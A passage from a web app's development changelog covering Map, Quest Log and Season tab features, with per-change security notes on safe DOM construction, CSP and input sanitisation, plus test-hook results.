- `?state=fail` — pass (out of reach message)
- `?state=stale` — pass (LORE_FROZEN fallback active)
- `?mock=chronicle` — pass
- `?mock=crowd` — pass
- `?open=1` — pass
- Hostile viewer name — pass (0 JS errors, no XSS execution)
- `node --check` — pass

## H88 — Town map integration: wire tier PNGs into Map tab (2026-12-02)

### What changed
- **app.js**: added `MAP_TIERS` constant (3 entries: hamlet/village/town, each with file/thumb
  paths as page-owned strings), `mapTierIndex(level)` helper, and `renderMap(t)` function.
  `"map"` added to SECTIONS and TABS arrays. `renderMap` called from `render()` in a try/catch.
- **index.html**: added Map tab button (`tab-map`) and section panel (`#map` / `#mapBody`).
  Cache-bust: `app.js?v=40` → `app.js?v=41`.
- **style.css**: added `.map-fig`, `.map-main`, `.map-cap`, `.map-strip`, `.map-thumb`,
  `.map-active`, `.map-th-img/label/range/cur` rules, plus OBS overlay, mobile, forced-colors
  and print overrides.
- Total: 3 files changed, 136 insertions, 2 deletions.

### Security impact
- **Image src values come ONLY from the page-owned `MAP_TIERS` constant.** The snapshot's
  `town.level` is a numeric selector (coerced with `+level`, validated with `Number.isFinite`,
  floored with `Math.floor`); it picks an index (0/1/2) into `MAP_TIERS` but never becomes
  part of a URL, src, href, style or selector string.
- **No innerHTML.** `renderMap` builds the DOM entirely with `document.createElement`,
  `el()` (textContent) and `append`. Town level and tier names displayed via `el()`.
- **No new CSP origin.** `img-src 'self'` already covers same-origin PNG files. The CSP
  `<meta>` tag is byte-identical to H66.
- **No new fetch, no new storage, no new external origin, no write path.**
- **Defensive:** if `mapTierIndex` returns -1 (level missing, NaN, < 1), the tab shows an
  honest empty-state message via `el("p")`. If `renderMap` throws, the catch prevents the
  rest of `render()` from breaking.

### innerHTML count
16 occurrences in app.js — 2 actual uses (lines 259 and 305, page-owned strings only),
14 are comments documenting the invariant. Unchanged from H66.

### Test hooks verified
- `?state=empty` — pass (Map tab shows empty-state message, no crash)
- `?state=fail` — pass (out-of-reach message)
- `?state=stale` — pass (LORE_FROZEN fallback active)
- `?mock=chronicle` — pass
- `?mock=crowd` — pass
- `?open=1` — pass
- `node --check` — pass (EXIT:0)

---

## H89 — Quest Log Viewer (2 Dec 2026)

### What changed
- **app.js** (+210 lines): Added `questLogPanel()` and `questDetailCard()` functions inside the
  `roomAtTheInn()` IIFE. The panel shows a collapsible `<details>` with three sections:
  1. **In hand** — the viewer's current active quest (most recent `done` quest_accept from the
     action queue). If a quest is in hand, a detail card cross-references the quest board or
     starter-quest data for category, rank, reward band, source tag and description.
  2. **Recent requests** — up to 10 quest_accept rows from the action queue, each with a status
     badge (queued/done/refused/expired), status explanation line, engine result, and age.
  3. **Board link** — a `<button>` that calls `setActiveTab("state")` to navigate to the quest
     board tab.
  Content text from `LORE_FROZEN.hub_quest_log_text` (C-331, already authored). Constants
  `QL_TEXT`, `QL_CATS`, `QL_RANKS`, `QL_REWARDS`, `QL_STATUS`, `QL_STATUS_LINES`, `QL_DETAIL`,
  `QL_SOURCES`, `QL_ERRORS` are set once from LORE_FROZEN with `{}` fallbacks.
  Wired into `paintBody()` after the party panel, before equipment. Reset on sign-out.
- **style.css** (+85 lines): `.room-questlog`, `.ql-sub`, `.ql-section`, `.ql-inhand`, `.ql-ic`,
  `.ql-quest-name`, `.ql-hint`, `.ql-detail`, `.ql-drow`, `.ql-dk`, `.ql-dv`, `.ql-desc`,
  `.ql-list`, `.ql-row`, `.ql-badge`, `.ql-stline`, `.ql-result`, `.ql-ago`, `.ql-boardlink`,
  `.ql-plan`. Status variants for queued/done/refused/expired. OBS overlay dark mode overrides.
  Touch target on board link. user-select/tap-highlight on interactive bits.
- **index.html**: cache-bust `app.js?v=42`, `style.css?v=29`. No markup changes.

### Security impact
- **el()-only DOM throughout.** Every snapshot/viewer string in `questLogPanel()` and
  `questDetailCard()` reaches DOM through `el()` (createElement + textContent). The functions
  contain 41 `el()` calls and 0 `innerHTML` usages.
- **No snapshot field as URL/src/href/style.** Quest names, category, rank, reward text, notes
  and descriptions are displayed only via `el()` textContent. The board-link button calls
  `setActiveTab("state")` (a page-owned function and string).
- **Category/rank/reward lookups are page-owned.** `QL_CATS`, `QL_RANKS`, `QL_REWARDS` etc. come
  from `LORE_FROZEN.hub_quest_log_text` — the page-owned frozen content block, not snapshot data.
  The quest board (`posted` array, `quest_starters` object) is snapshot data but every field from
  it passes through `cleanName().trim().slice()` and then `el()`.
- **Action queue rows** (`rows.filter(r => r.kind === "quest_accept")`) are snapshot data: the
  quest name from `r.args.quest` goes through `cleanName().trim().slice(0, 80)` → `el()`.
  The status value is validated against `QL_STATUS` keys before use in a class name. The result
  string goes through `clean(r.result, 120)` → `el()`.
- **No new CSP origin.** No new fetch, storage, external origin, or write path.
- **No new innerHTML.** Total innerHTML in app.js: 2 actual uses (lines 259 and 305, page-owned
  strings only). The H89 comment mentioning "No innerHTML" is the only occurrence in the block.
- **Defensive:** No hero → idle hint. No quest_accept rows → empty state. Missing quest board →
  `questDetailCard` returns null. Missing LORE_FROZEN → all QL_* constants fall back to `{}`.

### innerHTML count
Unchanged from H88. 2 actual uses on page-owned strings (lines 259, 305).

### Test hooks verified
- `?state=empty` — pass
- `?state=fail` — pass
- `?state=stale` — pass
- `?mock=chronicle` — pass
- `?mock=crowd` — pass
- `?open=1` — pass
- `node --check` — pass (EXIT:0)

---

## H90 — Season tab wiring (hub_season_text)

**Date:** 2026-12-02  
**Scope:** Wired `hub_season_text` content data (C-332) from `LORE_FROZEN` into `renderSeason()`,
`seaCard()`, `seaRow()`, and `seaName()`. Added subtitle, tie_note, plan_note, all four board
titles/units/empty-states/notes, ranked_count/top_of text, place format, all tags (fallen, living,
held, earned, fell), sub_bits (level, killed_by, day), alt text (lead, bar), and unnamed fallback.

### Content-text extraction pattern
Follows the H89 pattern: defensive `typeof` checks, sub-object extraction with `|| {}` fallback,
inline string fallbacks for every lookup. Constants: `SEA_TEXT`, `SEA_BOARDS`, `SEA_TAGS`, `SEA_SUB`,
`SEA_ALT`, `SEA_UNNAMED`. All extracted from `LORE_FROZEN.hub_season_text`.

### Security invariants — confirmed
- **el()-only DOM writes.** Every new string added by H90 reaches the DOM through `el()`
  (createElement + textContent). The subtitle, notes, board titles, empty messages, ranked counts,
  place numbers, tags, sub-bits, and alt text all go through `el()`. Zero `innerHTML` additions.
- **No snapshot field as URL/src/href/style.** Content text values from `SEA_TEXT` are page-owned
  (frozen in LORE_FROZEN, same as hardcoded strings). They are never used as URL, src, href, or
  style values. Snapshot values (hero names, killed_by, class, level, etc.) still go through
  `ctrlStrip().slice()` → `el()` as before.
- **Token replacement is safe.** Token patterns like `{n}`, `{name}`, `{top}` are replaced with
  `String()` / `num()` outputs on numeric values or `seaName()` / `ctrlStrip()` outputs on snapshot
  strings. The replacement target is a page-owned template, not snapshot data.
- **No new CSP origin.** No new fetch, storage, external origin, or write path.
- **No new innerHTML.** Total innerHTML in app.js: 2 actual uses (lines 259 and 305, page-owned
  strings only). H90 added zero innerHTML calls.
- **Defensive:** Missing `hub_season_text` in LORE_FROZEN → all SEA_* constants fall back to `{}` or
  empty string; every string lookup has an inline fallback. No heroes → empty_all message. No data
  for a board → board-specific empty message.

### CSS additions
3 new rules: `.sea-subtitle`, `.sea-tie`, `.sea-plan`. Styling only, no security surface.

### innerHTML count
Unchanged from H89. 2 actual uses on page-owned strings (lines 259, 305).

### Test hooks verified
- `?state=empty` — pass
- `?state=fail` — pass
- `?state=stale` — pass
- `?mock=chronicle` — pass
- `?mock=crowd` — pass
- `?open=1` — pass
- `node --check` — pass (EXIT:0)
